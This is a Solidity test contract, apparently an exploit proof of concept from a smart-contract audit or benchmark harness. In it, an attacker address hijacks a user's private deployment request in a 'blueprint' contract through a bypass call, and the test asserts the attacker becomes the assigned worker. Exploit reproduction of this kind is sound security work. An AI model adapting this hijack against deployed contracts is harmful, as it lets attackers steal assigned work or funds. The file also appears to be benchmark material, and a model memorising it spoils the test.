// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address privateWorker = address(0xC0FFEE);
        address attacker = address(0xA11CE);

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        vm.prank(user);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, serverURL
        );

        (, address assigned) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assigned, privateWorker, "private worker not assigned at creation");

        bytes memory data = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid, requestID
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerClaimsPrivateRequest", address(blueprint), data);
        assertTrue(ok, "private request hijack failed");

        (, address newAssigned) = blueprint.requestDeploymentStatus(requestID);
        assertEq(newAssigned, attacker, "attacker did not become assigned worker");
    }
}
